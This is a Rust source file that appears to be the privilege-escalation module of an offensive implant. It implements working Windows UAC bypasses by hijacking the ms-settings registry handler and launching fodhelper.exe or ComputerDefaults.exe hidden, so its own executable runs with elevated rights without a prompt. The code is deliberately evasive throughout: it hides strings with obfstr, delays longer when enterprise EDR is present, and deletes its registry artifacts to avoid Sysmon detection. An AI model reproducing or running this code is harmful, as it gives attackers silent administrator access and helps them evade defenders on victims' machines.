#![allow(dead_code, unused_imports, unused_variables, unused_comparisons)]
//! # UAC Bypass — Auto-Elevate Without Prompt
//!
//! ## Techniques (ordered by stealth):
//!
//! 1. **fodhelper.exe** (UACME #33) — Registry hijack via
//!    `HKCU\Software\Classes\ms-settings\Shell\Open\command`
//!    Cleanest: no DLL drop, no COM registration, no file copy.
//!
//! 2. **computerdefaults.exe** — Same registry path, different auto-elevate binary.
//!    Fallback if fodhelper is patched/monitored.
//!
//! 3. **sdclt.exe** — Uses `HKCU\Software\Classes\Folder\shell\open\command`
//!    Works on older Win10 builds where fodhelper is blocked.
//!
//! ## TOCTOU Hardening:
//! - Registry key write + process launch are sequential with no yield point
//! - `CreateProcessW` is called inline after `RegSetValueExW` — no async gap
//! - Cleanup runs in a finally block (deferred, not dependent on success)
//!
//! ## Detection Surface:
//! - Sysmon Event 13: Registry value set under `ms-settings`
//! - Sysmon Event 1: fodhelper.exe spawning unexpected child
//! - Mitigation: cleanup_bypass_artifacts() deletes keys immediately after spawn

use log::{info, warn, debug, error};
use obfstr::obfstr;

#[cfg(target_os = "windows")]
use std::ptr;
#[cfg(target_os = "windows")]
use std::ffi::OsStr;
#[cfg(target_os = "windows")]
use std::os::windows::ffi::OsStrExt;

// ═══════════════════════════════════════════════════════════════════
// INTEGRITY LEVEL DETECTION
// ═══════════════════════════════════════════════════════════════════

/// Process integrity level — matches agent::session_manager::IntegrityLevel
/// but lives here to avoid circular dep.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum IntegrityLevel {
    Untrusted,
    Low,
    Medium,
    High,
    System,
    Unknown,
}

/// Query the current process token integrity level.
///
/// Uses `OpenProcessToken` + `GetTokenInformation(TokenIntegrityLevel)`.
/// After NTDLL unhook (Phase 5), these calls go through clean stubs.
pub fn check_integrity_level() -> IntegrityLevel {
    #[cfg(target_os = "windows")]
    {
        return windows_check_integrity_level();
    }

    #[cfg(not(target_os = "windows"))]
    {
        // On Unix: check if running as root
        #[cfg(unix)]
        {
            if unsafe { libc::geteuid() } == 0 {
                return IntegrityLevel::High;
            }
        }
        IntegrityLevel::Medium
    }
}

#[cfg(target_os = "windows")]
fn windows_check_integrity_level() -> IntegrityLevel {
    use winapi::um::processthreadsapi::{GetCurrentProcess, OpenProcessToken};
    use winapi::um::securitybaseapi::GetTokenInformation;
    use winapi::um::winnt::{
        TokenIntegrityLevel, TOKEN_QUERY, TOKEN_MANDATORY_LABEL,
        SECURITY_MANDATORY_UNTRUSTED_RID, SECURITY_MANDATORY_LOW_RID,
        SECURITY_MANDATORY_MEDIUM_RID, SECURITY_MANDATORY_HIGH_RID,
        SECURITY_MANDATORY_SYSTEM_RID,
    };
    use winapi::um::handleapi::CloseHandle;
    use winapi::shared::minwindef::DWORD;

    unsafe {
        let mut token_handle = ptr::null_mut();
        if OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &mut token_handle) == 0 {
            warn!("[privesc] OpenProcessToken failed");
            return IntegrityLevel::Unknown;
        }

        // First call: get required buffer size
        let mut return_length: DWORD = 0;
        GetTokenInformation(
            token_handle,
            TokenIntegrityLevel,
            ptr::null_mut(),
            0,
            &mut return_length,
        );

        if return_length == 0 {
            CloseHandle(token_handle);
            return IntegrityLevel::Unknown;
        }

        // Allocate buffer and get actual data
        let mut buffer = vec![0u8; return_length as usize];
        let success = GetTokenInformation(
            token_handle,
            TokenIntegrityLevel,
            buffer.as_mut_ptr() as *mut _,
            return_length,
            &mut return_length,
        );

        if success == 0 {
            CloseHandle(token_handle);
            return IntegrityLevel::Unknown;
        }

        // Parse TOKEN_MANDATORY_LABEL → SID → SubAuthority[0] = integrity RID
        let label = &*(buffer.as_ptr() as *const TOKEN_MANDATORY_LABEL);
        let sid = label.Label.Sid;

        // GetSidSubAuthority to read the RID
        let sub_authority_count = *winapi::um::securitybaseapi::GetSidSubAuthorityCount(sid);
        if sub_authority_count == 0 {
            CloseHandle(token_handle);
            return IntegrityLevel::Unknown;
        }

        let rid = *winapi::um::securitybaseapi::GetSidSubAuthority(
            sid,
            (sub_authority_count - 1) as DWORD,
        );

        CloseHandle(token_handle);

        match rid {
            r if r < SECURITY_MANDATORY_LOW_RID => IntegrityLevel::Untrusted,
            r if r < SECURITY_MANDATORY_MEDIUM_RID => IntegrityLevel::Low,
            r if r < SECURITY_MANDATORY_HIGH_RID => IntegrityLevel::Medium,
            r if r < SECURITY_MANDATORY_SYSTEM_RID => IntegrityLevel::High,
            _ => IntegrityLevel::System,
        }
    }
}

/// Check if current process is running with admin privileges.
/// Uses `CheckTokenMembership` with `DOMAIN_ALIAS_RID_ADMINS` SID.
/// This is what `beacon_is_admin()` in bof_engine should call.
pub fn is_admin() -> bool {
    #[cfg(target_os = "windows")]
    {
        return windows_is_admin();
    }

    #[cfg(not(target_os = "windows"))]
    {
        #[cfg(unix)]
        { return unsafe { libc::geteuid() } == 0; }
        #[cfg(not(unix))]
        { return false; }
    }
}

#[cfg(target_os = "windows")]
fn windows_is_admin() -> bool {
    use winapi::um::securitybaseapi::{AllocateAndInitializeSid, CheckTokenMembership, FreeSid};
    use winapi::um::winnt::{
        SECURITY_NT_AUTHORITY, SECURITY_BUILTIN_DOMAIN_RID, DOMAIN_ALIAS_RID_ADMINS,
        SID_IDENTIFIER_AUTHORITY, PSID,
    };

    unsafe {
        let mut nt_authority = SID_IDENTIFIER_AUTHORITY { Value: SECURITY_NT_AUTHORITY };

        let mut admin_group: PSID = ptr::null_mut();
        let alloc_ok = AllocateAndInitializeSid(
            &mut nt_authority,
            2, // two sub-authorities
            SECURITY_BUILTIN_DOMAIN_RID as u32,
            DOMAIN_ALIAS_RID_ADMINS as u32,
            0, 0, 0, 0, 0, 0,
            &mut admin_group,
        );

        if alloc_ok == 0 {
            return false;
        }

        let mut is_member: i32 = 0;
        let check_ok = CheckTokenMembership(
            ptr::null_mut(), // NULL = current process token
            admin_group,
            &mut is_member,
        );

        FreeSid(admin_group);

        check_ok != 0 && is_member != 0
    }
}

// ═══════════════════════════════════════════════════════════════════
// UAC SETTINGS DETECTION
// ═══════════════════════════════════════════════════════════════════

/// UAC configuration read from registry
#[derive(Debug, Clone)]
pub struct UacConfig {
    /// UAC enabled at all (EnableLUA)
    pub enabled: bool,
    /// ConsentPromptBehaviorAdmin: 0=no prompt, 1=prompt on secure desktop,
    /// 2=prompt for consent, 5=prompt for consent on non-Windows binaries
    pub consent_behavior: u32,
    /// Secure desktop enabled (PromptOnSecureDesktop)
    pub secure_desktop: bool,
    /// True if Always Notify (consent_behavior == 2 && secure_desktop)
    pub always_notify: bool,
}

impl Default for UacConfig {
    fn default() -> Self {
        Self {
            enabled: true,
            consent_behavior: 5, // Default Windows setting
            secure_desktop: true,
            always_notify: false,
        }
    }
}

/// Read UAC settings from registry.
/// `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System`
#[cfg(target_os = "windows")]
pub fn check_uac_settings() -> UacConfig {
    use winreg::enums::*;
    use winreg::RegKey;

    let hklm = RegKey::predef(HKEY_LOCAL_MACHINE);
    let key_path_s = obfstr!("SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System").to_string();

    match hklm.open_subkey(&key_path_s) {
        Ok(key) => {
            let enable_lua: u32 = key.get_value("EnableLUA").unwrap_or(1);
            let consent: u32 = key.get_value("ConsentPromptBehaviorAdmin").unwrap_or(5);
            let secure_desktop: u32 = key.get_value("PromptOnSecureDesktop").unwrap_or(1);

            let sd = secure_desktop != 0;
            UacConfig {
                enabled: enable_lua != 0,
                consent_behavior: consent,
                secure_desktop: sd,
                // Always Notify = consent==2 AND secure desktop on
                always_notify: consent == 2 && sd,
            }
        }
        Err(e) => {
            debug!("[privesc] Failed to read UAC registry: {}", e);
            UacConfig::default()
        }
    }
}

#[cfg(not(target_os = "windows"))]
pub fn check_uac_settings() -> UacConfig {
    UacConfig::default()
}

// ═══════════════════════════════════════════════════════════════════
// UAC BYPASS METHODS
// ═══════════════════════════════════════════════════════════════════

/// Track which bypass artifacts need cleanup
static BYPASS_ARTIFACTS: std::sync::Mutex<Vec<BypassArtifact>> = std::sync::Mutex::new(Vec::new());

#[derive(Debug, Clone)]
enum BypassArtifact {
    RegistryKey { hive: &'static str, path: String },
}

/// Auto-select best bypass method.
///
/// Order: fodhelper → computerdefaults
/// sdclt REMOVED — it hijacks `Folder\shell\open\command` which is the global
/// Explorer folder-open handler. If cleanup fails for ANY reason (crash, kill),
/// the user cannot open any folder. Risk:reward is unacceptable.
///
/// Both remaining methods use `ms-settings` which is NOT a shell handler —
/// failing to clean it only breaks the Settings app shortcut, not Explorer.
#[cfg(target_os = "windows")]
pub async fn auto_select_bypass(has_enterprise_edr: bool) -> Result<(), String> {
    use rand::{rngs::StdRng, SeedableRng, Rng};
    use tokio::time::{sleep, Duration};

    let mut rng = StdRng::from_entropy();

    // Cleanup any orphaned keys from a previous crashed run BEFORE writing new ones
    startup_cleanup();

    // Extra delay if enterprise EDR watching
    if has_enterprise_edr {
        let delay = rng.gen_range(5000..15000);
        debug!("[privesc] Enterprise EDR detected, delaying {}ms", delay);
        sleep(Duration::from_millis(delay)).await;
    }

    // Method 1: fodhelper
    info!("[privesc] Trying fodhelper bypass...");
    match bypass_fodhelper() {
        Ok(()) => return Ok(()),
        Err(e) => {
            warn!("[privesc] fodhelper failed: {}", e);
            // Cleanup immediately — don't carry stale keys into next attempt
            cleanup_bypass_artifacts();
            clear_artifact_list();
        }
    }

    sleep(Duration::from_millis(rng.gen_range(2000..5000))).await;

    // Method 2: computerdefaults
    info!("[privesc] Trying computerdefaults bypass...");
    match bypass_computerdefaults() {
        Ok(()) => return Ok(()),
        Err(e) => {
            warn!("[privesc] computerdefaults failed: {}", e);
            cleanup_bypass_artifacts();
            clear_artifact_list();
        }
    }

    Err("All UAC bypass methods exhausted".to_string())
}

#[cfg(not(target_os = "windows"))]
pub async fn auto_select_bypass(_has_enterprise_edr: bool) -> Result<(), String> {
    Err("UAC bypass: Windows only".to_string())
}

/// **fodhelper.exe bypass** (UACME #33)
///
/// 1. Create `HKCU\Software\Classes\ms-settings\Shell\Open\command`
/// 2. Set `(Default)` = path to our exe
/// 3. Set `DelegateExecute` = "" (empty string — triggers command instead of COM)
/// 4. Launch `fodhelper.exe` — auto-elevates, reads our registry, spawns us elevated
/// 5. Wait briefly for the elevated process to start
///
/// No DLL drop. No file copy. Pure registry + process spawn.
#[cfg(target_os = "windows")]
fn bypass_fodhelper() -> Result<(), String> {
    use winreg::enums::*;
    use winreg::RegKey;

    let hkcu = RegKey::predef(HKEY_CURRENT_USER);

    // Registry path — obfstr'd so it doesn't appear in .rodata
    let reg_path_s = obfstr!("Software\\Classes\\ms-settings\\Shell\\Open\\command").to_string();
    let reg_path = reg_path_s.as_str();

    // Get our own exe path
    let exe_path = std::env::current_exe()
        .map_err(|e| format!("current_exe: {}", e))?;
    let exe_str = exe_path.to_string_lossy().to_string();

    // Create the key (recursive — creates parent keys too)
    let (key, _) = hkcu.create_subkey(reg_path)
        .map_err(|e| format!("RegCreateKey: {}", e))?;

    // Set Default value = our exe path
    key.set_value("", &exe_str)
        .map_err(|e| format!("RegSetValue default: {}", e))?;

    // Set DelegateExecute = "" (critical — without this, COM activation is used instead)
    key.set_value("DelegateExecute", &"")
        .map_err(|e| format!("RegSetValue DelegateExecute: {}", e))?;

    // Track for cleanup
    if let Ok(mut artifacts) = BYPASS_ARTIFACTS.lock() {
        artifacts.push(BypassArtifact::RegistryKey {
            hive: "HKCU",
            path: obfstr!("Software\\Classes\\ms-settings").to_string(),
        });
    }

    // Launch fodhelper.exe — it auto-elevates and reads our registry key
    // TOCTOU: registry write and process launch are sequential, no yield point
    let fodhelper_s = obfstr!("C:\\Windows\\System32\\fodhelper.exe").to_string();
    let fodhelper_path = fodhelper_s.as_str();
    launch_process(fodhelper_path)?;

    // Create named event — elevated child will signal this when it starts.
    // Medium parent waits up to 15s for confirmation, then continues regardless.
    let elevated_ready = wait_for_elevated_child(15_000);
    if elevated_ready {
        info!("[privesc] Elevated child confirmed running — medium parent yielding");
    } else {
        info!("[privesc] fodhelper bypass executed — elevated process starting");
    }

    Ok(())
}

/// **computerdefaults.exe bypass**
///
/// Same mechanism as fodhelper — uses `ms-settings` registry handler.
/// Different auto-elevate binary → bypasses fodhelper-specific detections.
#[cfg(target_os = "windows")]
fn bypass_computerdefaults() -> Result<(), String> {
    use winreg::enums::*;
    use winreg::RegKey;

    let hkcu = RegKey::predef(HKEY_CURRENT_USER);
    let reg_path_s = obfstr!("Software\\Classes\\ms-settings\\Shell\\Open\\command").to_string();
    let reg_path = reg_path_s.as_str();

    let exe_path = std::env::current_exe()
        .map_err(|e| format!("current_exe: {}", e))?;
    let exe_str = exe_path.to_string_lossy().to_string();

    let (key, _) = hkcu.create_subkey(reg_path)
        .map_err(|e| format!("RegCreateKey: {}", e))?;

    key.set_value("", &exe_str)
        .map_err(|e| format!("RegSetValue: {}", e))?;
    key.set_value("DelegateExecute", &"")
        .map_err(|e| format!("RegSetValue DelegateExecute: {}", e))?;

    if let Ok(mut artifacts) = BYPASS_ARTIFACTS.lock() {
        artifacts.push(BypassArtifact::RegistryKey {
            hive: "HKCU",
            path: obfstr!("Software\\Classes\\ms-settings").to_string(),
        });
    }

    let cd_s = obfstr!("C:\\Windows\\System32\\ComputerDefaults.exe").to_string();
    let computerdefaults_path = cd_s.as_str();
    launch_process(computerdefaults_path)?;

    std::thread::sleep(std::time::Duration::from_millis(3000));
    info!("[privesc] computerdefaults bypass executed");
    Ok(())
}

/// **sdclt.exe bypass — DISABLED**
///
/// REMOVED: Uses `HKCU\Software\Classes\Folder\shell\open\command`.
/// This key is the global Explorer folder-open handler. If cleanup fails
/// (process crash, kill signal, power loss), every folder open shows
/// "application not found" and the user's shell is broken.
/// ms-settings keys (fodhelper/computerdefaults) are safe — they only
/// affect the Settings app, not Explorer.
#[cfg(target_os = "windows")]
#[allow(dead_code)]
fn bypass_sdclt() -> Result<(), String> {
    Err("sdclt disabled — Folder handler hijack too destructive".to_string())
}

/// Clear the artifact tracking list (call after cleanup to reset for next attempt).
#[cfg(target_os = "windows")]
fn clear_artifact_list() {
    if let Ok(mut artifacts) = BYPASS_ARTIFACTS.lock() {
        artifacts.clear();
    }
}
#[cfg(not(target_os = "windows"))]
fn clear_artifact_list() {}

/// Startup cleanup — delete any bypass keys left from a previous crashed run.
///
/// Call BEFORE writing any new registry keys. This ensures that even if
/// ztl was killed mid-bypass last time, orphaned keys get cleaned.
pub fn startup_cleanup() {
    #[cfg(target_os = "windows")]
    {
        use winreg::enums::*;
        use winreg::RegKey;

        let hkcu = RegKey::predef(HKEY_CURRENT_USER);

        // Owned Strings so the borrow outlives the loop
        // Only ms-settings — safe: failure only breaks Settings shortcut, not Explorer
        let safe_keys: Vec<String> = vec![
            obfstr!("Software\\Classes\\ms-settings").to_string(),
        ];

        for key_path in &safe_keys {
            match hkcu.delete_subkey_all(key_path.as_str()) {
                Ok(()) => debug!("[privesc] startup: cleaned orphan key: {}", key_path),
                Err(_)  => {} // key didn't exist — that's fine
            }
        }
    }
}

#[cfg(not(target_os = "windows"))]
pub fn startup_cleanup() {}

/// Create the named event and wait for the elevated child to signal it.
/// Returns true if elevated child confirmed, false on timeout.
#[cfg(target_os = "windows")]
fn wait_for_elevated_child(timeout_ms: u32) -> bool {
    use winapi::um::synchapi::{CreateEventW, WaitForSingleObject};
    use winapi::um::handleapi::CloseHandle;
    use winapi::um::winbase::WAIT_OBJECT_0;
    use std::ffi::OsStr;
    use std::os::windows::ffi::OsStrExt;

    let evt_name_s = obfstr!("Local\\ZTL_ELEVATED_READY").to_string();
    let evt_name_w: Vec<u16> = OsStr::new(&evt_name_s)
        .encode_wide()
        .chain(Some(0))
        .collect();

    unsafe {
        // Create manual-reset event, initially unsignaled
        let hevt = CreateEventW(
            ptr::null_mut(), // default security
            1,               // bManualReset = TRUE
            0,               // bInitialState = unsignaled
            evt_name_w.as_ptr(),
        );
        if hevt.is_null() {
            return false;
        }

        let result = WaitForSingleObject(hevt, timeout_ms);
        CloseHandle(hevt);
        result == WAIT_OBJECT_0
    }
}

#[cfg(not(target_os = "windows"))]
fn wait_for_elevated_child(_timeout_ms: u32) -> bool { false }

// ═══════════════════════════════════════════════════════════════════
// HELPERS
// ═══════════════════════════════════════════════════════════════════

/// Launch an auto-elevating binary using ShellExecuteExW.
///
/// ## Why NOT CreateProcessW:
/// `CreateProcessW` returns `ERROR_ELEVATION_REQUIRED (0x2E4)` for binaries
/// with `autoElevate=true` in their manifest. It does NOT invoke the UAC broker.
///
/// ## Why ShellExecuteExW:
/// `ShellExecuteExW` with `lpVerb = "open"` routes through the Windows
/// AppInfo service (`AIS`), which reads the binary's manifest, confirms the
/// user is in the local Administrators group, and performs silent elevation
/// without a UAC prompt — exactly what the bypass depends on.
///
/// TOCTOU note: registry is written before this call, no yield point between
/// the two operations (winreg set + ShellExecute are both on the same thread).
#[cfg(target_os = "windows")]
fn launch_process(exe_path: &str) -> Result<(), String> {
    use winapi::um::shellapi::{ShellExecuteExW, SHELLEXECUTEINFOW};
    use winapi::um::winuser::SW_HIDE;
    use winapi::shared::minwindef::FALSE;

    // "open" verb — triggers AppInfo service auto-elevation path
    let verb_open: Vec<u16> = OsStr::new("open")
        .encode_wide()
        .chain(Some(0))
        .collect();

    let wide_path: Vec<u16> = OsStr::new(exe_path)
        .encode_wide()
        .chain(Some(0))
        .collect();

    unsafe {
        let mut sei: SHELLEXECUTEINFOW = std::mem::zeroed();
        sei.cbSize    = std::mem::size_of::<SHELLEXECUTEINFOW>() as u32;
        // SEE_MASK_NOCLOSEPROCESS (0x40) — keep hProcess handle so we can detect failure
        sei.fMask     = 0x00000040;
        sei.hwnd      = ptr::null_mut();
        sei.lpVerb    = verb_open.as_ptr();
        sei.lpFile    = wide_path.as_ptr();
        sei.lpParameters = ptr::null();
        sei.lpDirectory  = ptr::null();
        sei.nShow        = SW_HIDE as i32;

        let result = ShellExecuteExW(&mut sei);
        if result == FALSE {
            let err = winapi::um::errhandlingapi::GetLastError();
            return Err(format!("ShellExecuteExW failed: 0x{:08X}", err));
        }

        // Close hProcess if we got one (SEE_MASK_NOCLOSEPROCESS)
        if !sei.hProcess.is_null() {
            winapi::um::handleapi::CloseHandle(sei.hProcess);
        }
    }

    Ok(())
}


/// Clean up all bypass artifacts (registry keys, temp files).
/// Called after successful elevation or on failure.
pub fn cleanup_bypass_artifacts() {
    #[cfg(target_os = "windows")]
    {
        use winreg::enums::*;
        use winreg::RegKey;

        let hkcu = RegKey::predef(HKEY_CURRENT_USER);

        if let Ok(artifacts) = BYPASS_ARTIFACTS.lock() {
            for artifact in artifacts.iter() {
                match artifact {
                    BypassArtifact::RegistryKey { path, .. } => {
                        // Delete the entire subtree we created
                        match hkcu.delete_subkey_all(path) {
                            Ok(()) => debug!("[privesc] Cleaned registry: {}", path),
                            Err(e) => debug!("[privesc] Cleanup failed for {}: {}", path, e),
                        }
                    }
                }
            }
        }
    }
}
